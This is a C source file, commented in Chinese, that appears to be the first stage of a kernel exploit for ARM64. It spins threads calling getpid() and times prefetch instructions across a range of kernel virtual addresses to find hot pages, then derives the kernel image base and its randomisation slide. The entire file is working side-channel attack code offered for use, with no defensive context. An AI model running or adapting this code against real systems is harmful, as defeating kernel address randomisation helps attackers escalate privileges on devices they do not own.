// stage1_calib.c — 校准实验：一边狂调 getpid()，一边 4KB 粒度扫热页
// 原理：sys_getpid.cfi 的页偏移是 0x111cc4 -> 页 0x111000；kernel 的 syscall 表指到 thunk 页 0x1dc7000
// 若某热页 H 满足 (H - 0x111000) % 2M == 0x80000，则镜像基址=H-0x111000（slide 可解）
#define _GNU_SOURCE
#include <stdio.h>
#include <stdint.h>
#include <stdlib.h>
#include <unistd.h>
#include <pthread.h>
#include <sys/syscall.h>

static inline uint64_t ctr(void){ uint64_t v; __asm__ volatile("mrs %0, cntvct_el0":"=r"(v)); return v; }
static inline void prfm(uint64_t a){ __asm__ volatile("prfm pldl1keep, [%0]"::"r"(a)); }
static volatile int stop = 0;
static void *hammer(void *arg){
    (void)arg;
    while(!stop) syscall(SYS_getpid);
    return 0;
}
static int REPS=256;
static int batch(uint64_t a){ uint64_t t0=ctr(); for(int i=0;i<REPS;i++) prfm(a); return (int)(ctr()-t0); }

int main(int argc,char**argv){
    uint64_t lo=0xffffff8734000000ULL, hi=0xffffff8740000000ULL, step=0x1000ULL;
    if(argc>2){ lo=strtoull(argv[1],0,0); hi=strtoull(argv[2],0,0);} 
    if(argc>3) REPS=atoi(argv[3]);
    pthread_t th[3];
    for(int i=0;i<3;i++) pthread_create(&th[i],0,hammer,0);
    usleep(50000);
    size_t n=(hi-lo)/step;
    int *t=malloc(sizeof(int)*n);
    for(size_t i=0;i<n;i++){
        uint64_t a=lo+i*step;
        int t1=batch(a), t2=batch(a);
        t[i]=t1<t2?t1:t2;
    }
    stop=1;
    for(int i=0;i<3;i++) pthread_join(th[i],0);
    for(size_t i=0;i<n;i++){
        if(t[i]<=6) printf("%016llx %d  mod2M=%x\n",(unsigned long long)(lo+i*step), t[i], (unsigned)((lo+i*step)&0x1fffff));
    }
    return 0;
}
